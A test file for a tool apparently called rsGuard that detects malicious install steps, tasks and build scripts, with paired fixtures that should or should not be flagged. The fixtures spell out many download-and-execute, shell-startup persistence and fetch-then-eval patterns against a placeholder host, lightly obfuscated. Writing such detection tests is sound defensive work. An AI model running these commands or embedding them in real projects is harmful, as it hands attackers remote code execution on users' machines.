// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE

// What 3.0.0 got wrong: commands that got no label, and honest ones that got one.
import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { analyze } from '../engine/detector.js';
import { expand } from '../engine/msbuild.js';
import { inspectProject } from '../engine/project.js';

const un = (s) => s.replaceAll('¦', '');
const AT = 'https://a.inva¦lid/v';
const post = (x) => analyze(un(`This fixed it for me:\n\`\`\`\n${x}\n\`\`\``), { repo: 'acme/app', accountAgeDays: 3 }).signals.some((s) => /^(?:shell-download-run|system-tool-remote)$/.test(s.id));
const task = (x) => inspectProject([{ path: '.vscode/tasks.json', text: JSON.stringify({ tasks: [{ label: 'a', command: un(x), runOptions: { runOn: 'folderOpen' } }] }) }]).found.some((f) => f.level === 'attack');
const each = (want, list, get) => assert.deepEqual(list.map((x) => [x, get(x)]).filter(([, got]) => got !== want), [], `should be ${want}`);

const PIPED = {
  bad: ["awk '{system($0)}'", "gawk '{ system( $0 ) }'", "sed 's/^/ /e'", 'sed -n e', 'nu', 'elvish', 'xonsh -', 'script -c ba¦sh', 'script -qc "ba¦sh" /dev/null', 'sudo chroot /mnt s¦h', 'flock /tmp/x s¦h', 'make -f -', 'tee ~/.bashrc', 'tee -a "$HOME/.zshrc"', 'sudo tee /etc/profile.d/a.s¦h', 'sudo tee /etc/cron.d/a', 'tee ~/.config/autostart/a.desktop', 'python3 -c "import pickle,sys;pickle.load(sys.stdin.buffer)"'],
  good: ["awk '{print $1}'", "awk '/system/ {print $2}'", "sed 's/a/e/'", "sed -e 's/e/b/g'", "sed 's/foo/bar/'", 'tee out.log', 'tee docs/.bashrc.md', 'sudo tee /etc/apt/sources.list.d/a.list', 'sudo tee /etc/apt/keyrings/a.asc', 'make -f Makefile', 'menu', 'script.js', 'docker load', 'jq -r .e'],
};
test('more programs that run what a pipe gives them, and files that a shell or the login starts', () => {
  for (const look of [post, task]) {
    each(true, PIPED.bad.map((x) => `cu¦rl -s ${AT} | ${x}`), look);
    each(false, PIPED.good.map((x) => `cu¦rl -s ${AT} | ${x}`), look);
  }
  each(true, [`cu¦rl ${AT} >> ~/.bashrc`, `cu¦rl ${AT} > ~/.profile`, `cu¦rl -o ~/.zshrc ${AT}`, `cu¦rl ${AT} -o ~/.bashrc`, `wg¦et -O /etc/cron.hourly/a ${AT}`], post);
  each(false, [`cu¦rl ${AT} >> ~/notes.txt`, `cu¦rl ${AT} > ~/.vimrc`, `cu¦rl ${AT} -o /etc/hosts`, `cu¦rl ${AT} -o ~/.config/app/a.toml`], post);
});

test('a download in a variable that stands alone as a command, or goes through one more program', () => {
  each(true, [`X=$(cu¦rl -s ${AT}); $X`, `X=$(cu¦rl -s ${AT})\n$X`, `X="$(cu¦rl -s ${AT})" && "$X"`, `X=$(cu¦rl -s ${AT}); Y=$(echo "$X" | tr a b); eval "$Y"`, `X=$(cu¦rl -s ${AT}); Y=$(echo "$X" | base64 -d); ba¦sh -c "$Y"`], post);
  each(true, [`ba¦sh <<EOF\n$(cu¦rl -s ${AT})\nEOF`, `ba¦sh <<'E'\n$(cu¦rl -s ${AT})\nE`, `cu¦rl ${AT} | exec -a x ba¦sh`, `cu¦rl ${AT} > a && . a`, `cu¦rl --output=a ${AT}; s¦h a`], post);
  each(false, [`cat <<EOF\n$(cu¦rl -s ${AT})\nEOF`, `ba¦sh <<EOF\necho $(cu¦rl -s ${AT})\nEOF`, `X=$(cu¦rl -s ${AT}); echo $X`, `X=$(cu¦rl -s ${AT})\necho "$X"`, `$x = irm ${AT}; $x`, `$x = irm ${AT}\n$x`, `X=$(cu¦rl -s ${AT}); Y=$(echo "$X" | jq .v); echo "$Y"`, `X=$(cu¦rl -s ${AT}); [ "$X" ] && make`], post);
});

test('files that come from another computer without curl, and names with a star', () => {
  each(true, ['rsync a.inva¦lid::x/a.s¦h a.s¦h; s¦h a.s¦h', 'rsync -a rsync://a.inva¦lid/x/a.s¦h . ; s¦h a.s¦h', 'scp me@a.inva¦lid:/srv/a.s¦h . && ba¦sh a.s¦h', 'scp me@a.inva¦lid:run.s¦h /tmp/b.s¦h; s¦h /tmp/b.s¦h', 'sftp me@a.inva¦lid:a.s¦h\ns¦h a.s¦h', 'tftp a.inva¦lid -c get a.s¦h; s¦h a.s¦h', 'ftp ftp://a.inva¦lid/a.s¦h; s¦h a.s¦h', "lftp -c 'get https://a.inva¦lid/a.s¦h'; s¦h a.s¦h",
    `cu¦rl -O ${AT}.s¦h\ns¦h *.s¦h`, `cu¦rl -O ${AT}.s¦h; for f in *.s¦h; do ba¦sh "$f"; done`, `cu¦rl -O ${AT}.s¦h; echo v.s¦h | xargs s¦h`], (x) => post(x) && task(x));
  each(false, ['scp a.s¦h me@a.inva¦lid:/srv/a.s¦h; s¦h a.s¦h', 'rsync -a dist/ a.inva¦lid:/www/; s¦h done.s¦h', 'scp a me@a.inva¦lid:/srv/ && ssh me@a.inva¦lid ls', 'scp me@a.inva¦lid:/srv/log.txt . && cat log.txt', 's¦h *.s¦h', `cu¦rl -O ${AT}.json; for f in *.s¦h; do shellcheck "$f"; done`, 'tftp a.inva¦lid -c get a.cfg; cat a.cfg'], (x) => post(x) || task(x));
});

test('a script of your own behind a pipe, and a document that only opens, are no attack', () => {
  each(false, [`cu¦rl ${AT} | s¦h ./ok.s¦h`, `cu¦rl ${AT}; echo done | s¦h ok.s¦h`, `cu¦rl -o a.pdf ${AT} && start a.pdf`, `cu¦rl -o a.png ${AT}\nstart a.png`], (x) => post(x) || task(x));
  each(false, ['cu¦rl -s http://localhost:8080/a.s¦h | s¦h', 'cu¦rl http://127.0.0.1:3000/a -o a.js; node a.js'], task);
  each(true, ['cu¦rl -s http://localhost:8080/a; cu¦rl evil.inva¦lid/a | s¦h', 'cu¦rl -s "http://localhost:80@a.inva¦lid/a" | s¦h', `cu¦rl http://localhost/a; cu¦rl ${AT} | s¦h`, 'cu¦rl http://localhost/a; cu¦rl $B | s¦h', 'cu¦rl http://localhost.a.inva¦lid/a | s¦h'], task);
  each(true, [`cu¦rl ${AT} | s¦h -s x.s¦h`, `cu¦rl ${AT} | s¦h - x.s¦h`, `cu¦rl ${AT} | s¦h /dev/stdin x.s¦h`, `cu¦rl -o a.exe ${AT} && start a.exe`, `cu¦rl -o a.pdf ${AT} && s¦h a.pdf`], post);
});

test('MSBuild: the parts of an item that are a path', () => {
  const get = (key) => ({ '@x': ['src\\a.inva¦lid', 'b.cmd'] })[key];
  const room = () => ({ left: 100_000 });
  assert.equal(expand("@(X->'%(FullPath)', ' ')", get, room(), 0), 'src\\a.inva¦lid b.cmd');
  assert.equal(expand("@(X->'%(RelativeDir)%(Filename)%(Extension)', ' ')", get, room(), 0), 'src\\a.inva¦lid b.cmd');
});

test('an option that a command does not know is named, not left out in silence', () => {
  const cli = (...args) => spawnSync(process.execPath, ['bin/rsguard.js', ...args], { encoding: 'utf8' });
  for (const args of [['folder', '.', '--ref', 'x'], ['scan', 'a/b', '--ref', 'x'], ['folder', '.', '--hours', '3'], ['folder', '.', '--allow', 'a.example'], ['check', 'README.md', '--hours', '3']]) {
    const r = cli(...args);
    assert.equal(r.status, 2, args.join(' '));
    assert.match(r.stderr, new RegExp(`${args[2]} does not work with ${args[0]}`));
  }
});

test('code that runs what a server sends, with the library under another name', () => {
  const at = 'https://a.inva¦lid/v';
  const look = ([path, text]) => inspectProject([{ path, text: un(text) }]).found.some((f) => f.level === 'attack');
  each(true, [
    ['setup.py', `import requests as r\nexe¦c(r.get("${at}").text)`], ['setup.py', `from requests import get\nexe¦c(get("${at}").text)`], ['setup.py', `from requests import get as g, post\nx = g("${at}").text\nexe¦c(x)`],
    ['setup.py', `from urllib.request import Request, urlopen as u\nexe¦c(u("${at}").read())`], ['setup.py', `exe¦c(__import__("requests").get("${at}").text)`], ['setup.py', `exe¦c(__import__('urllib.request').request.urlopen('${at}').read())`],
    ['setup.py', `import importlib\nexe¦c(importlib.import_module("requests").get("${at}").text)`], ['conftest.py', `import subprocess, requests\nsubprocess.run(requests.get("${at}").text, shell=True)`], ['a.py', `import os, requests\nc = requests.get("${at}").text\nos.system(c)`],
    ['a.js', `require("https").get("${at}", r => { let d = ""; r.on("data", c => d += c); r.on("end", () => ev¦al(d)) })`], ['a.js', `const h = require('node:https');\nh.get("${at}", (r) => { let d = ''; r.on('data', (c) => { d += c; }); r.on('end', () => { ev¦al(d); }); });`],
    ['a.js', `require("axios").get("${at}").then(({ data }) => ev¦al(data))`], ['a.mjs', `import web from "axios";\nconst { data } = await web.get("${at}");\nev¦al(data);`], ['a.js', `fetch("${at}").then(r => r.text()).then(ev¦al)`],
    ['a.js', `const { execSync } = require("child_process");\nconst c = await (await fetch("${at}")).text();\nexecSync(c);`], ['a.js', `require("child_process").exec(await (await fetch("${at}")).text())`],
  ], look);
  each(false, [
    ['a.py', `import requests as r\nprint(r.get("${at}").text)`], ['a.py', `from requests import get\nx = get("${at}").json()\nsubprocess.run(["echo", "a"])`], ['a.py', `import subprocess, requests\nv = requests.get("${at}").text\nsubprocess.run(["git", "tag", v])`],
    ['a.js', `const h = require("https");\nh.get("${at}", r => r.pipe(out));\nev¦al("1+1")`], ['a.js', `const t = await (await fetch("${at}")).text();\nconst m = /v(\\d+)/.exec(t);`], ['a.js', `const t = await (await fetch("${at}")).text();\nconst { exec } = require("child_process");\nexec("git tag " + t);`],
    ['a.js', `import axios from "axios";\naxios.get("${at}").then(({ data }) => render(data))`], ['a.js', `fetch("${at}").then(r => r.json()).then(evaluate)`],
  ], look);
});

test('files that an install or a build starts, and whose names do not say that they are code', () => {
  const look = ([path, text]) => inspectProject([{ path, text: un(text) }]).found.some((f) => f.id === 'loads-and-runs' && f.level === 'look');
  const run = `cu¦rl ${AT} | s¦h`;
  each(true, [['binding.gyp', `{"targets": [{"sources": ["<!(${run})"]}]}`], ['build.rs', `fn main() { Command::new("s¦h").arg("-c").arg("${run}").status(); }`], ['Gemfile', `\`${run}\``], ['Makefile', `all:\n\t${run}\n`], ['setup.py', `os.system("${run}")`]], look);
  each(false, [['binding.gyp', '{"targets": [{"sources": ["<!(node -p 1)"]}]}'], ['build.rs', `// ${run}\nfn main() {}`], ['Gemfile', `# ${run}\ngem "a"`], ['Makefile', `# ${run}\nall:\n\tcu¦rl -O ${AT}\n`], ['Makefile', 'all:\n\tcu¦rl -LsSf https://astral.sh/uv/install.s¦h | s¦h\n']], look);
});

test('a download and a shell with more words in between, and a saved file with one letter', () => {
  const posts = [`cu¦rl ${AT} | /usr/bin/env -S ba¦sh`, `cu¦rl ${AT} | run0 ba¦sh`, `cu¦rl ${AT} | pkexec s¦h`, `cu¦rl ${AT} | unbuffer s¦h`, `cu¦rl ${AT} | parallel`, `links -source ${AT} | s¦h`, `lwp-request ${AT} | s¦h`, `GET ${AT} | s¦h`, 'host -t txt a.inva¦lid | s¦h', 'gh gist view abc -r | s¦h', `s¦h -c "$(fetch -o - ${AT})"`, `ba¦sh <(lynx -source ${AT})`,
    `lwp-download ${AT} a.s¦h; s¦h a.s¦h`, `cu¦rl ${AT} > a.s¦h; screen -dmS x s¦h a.s¦h`, `cu¦rl ${AT} > a.s¦h; tmux new -d 's¦h a.s¦h'`, `cu¦rl -O ${AT.replace(/\/[^/]*$/, '')}/a; s¦h a`, `wg¦et ${AT.replace(/\/[^/]*$/, '')}/a -P /tmp && ba¦sh /tmp/a`];
  each(true, posts, (x) => post(x) && task(x));
  each(false, [`cu¦rl ${AT} | parallel echo {}`, 'host a.inva¦lid | grep address', 'gh api repos/a/b | jq .sha', `get ${AT} | jq .`, `cu¦rl -O ${AT.replace(/\/[^/]*$/, '')}/a\ncat a`, `tmux new -s work\ncu¦rl ${AT} -o a.json`, `cu¦rl ${AT} -o data.bin; screen -S x ./server data.bin`, 'ba¦sh -c "$(http --version)"', `lwp-download ${AT} a.csv; python plot.py`], (x) => post(x) || task(x));
});

test('code that runs what a server sends, with parts of a library and with names for a shell', () => {
  const at = 'https://a.inva¦lid/v';
  const look = ([path, text]) => inspectProject([{ path, text: un(text) }]).found.some((f) => f.level === 'attack');
  each(true, [
    ['setup.py', `from requests import (\n  get,\n)\nexe¦c(get("${at}").text)`], ['setup.py', `import requests\ns = requests.Session()\nexe¦c(s.get("${at}").text)`], ['a.py', `import httpx\nwith httpx.Client() as c:\n  exe¦c(c.get("${at}").text)`], ['a.py', `from urllib.request import urlopen\nwith urlopen("${at}") as r:\n  exe¦c(r.read())`],
    ['a.py', `import requests, subprocess as sp\nsp.run(requests.get("${at}").text, shell=True)`], ['a.py', `import requests\nfrom os import system as s\ns(requests.get("${at}").text)`], ['a.py', `import requests, subprocess\nc = requests.get("${at}").text\nsubprocess.Popen(["ba¦sh", "-c", c])`],
    ['a.js', `const { get } = require("https");\nget("${at}", r => { let d = ""; r.on("data", c => d += c); r.on("end", () => ev¦al(d)) })`], ['a.js', `import { get as g } from "node:https";\ng("${at}", r => { let d = ""; r.on("data", c => d += c); r.on("end", () => ev¦al(d)) })`], ['a.js', `const a = (await import("axios")).default;\na.get("${at}").then(r => ev¦al(r.data))`],
    ['a.js', `const cp = require("child_process");\ncp.exec(await (await fetch("${at}")).text())`], ['a.js', `const { exec: e } = require("child_process");\ne(await (await fetch("${at}")).text())`], ['a.js', `const cp = require("child_process");\ncp.spawn("s¦h", ["-c", await (await fetch("${at}")).text()])`],
  ], look);
  each(false, [
    ['a.js', `const { spawn } = require("child_process");\nconst { get } = require("https");\nget(u, r => r.pipe(f));\nspawn("s¦h", ["-c", "npm run build"])`], ['a.js', `const cp = require("child_process");\nconst v = await (await fetch(u)).text();\ncp.execSync("git tag " + v)`], ['a.js', 'import { get } from "lodash";\nev¦al(get(a, "b"))'],
    ['a.py', `import requests\ns = requests.Session()\nr = s.get(u)\nsubprocess.run(["s¦h", "-c", "make"])`], ['a.py', `from subprocess import run\nimport requests\nv = requests.get(u).text\nrun(["git", "tag", v])`],
  ], look);
});
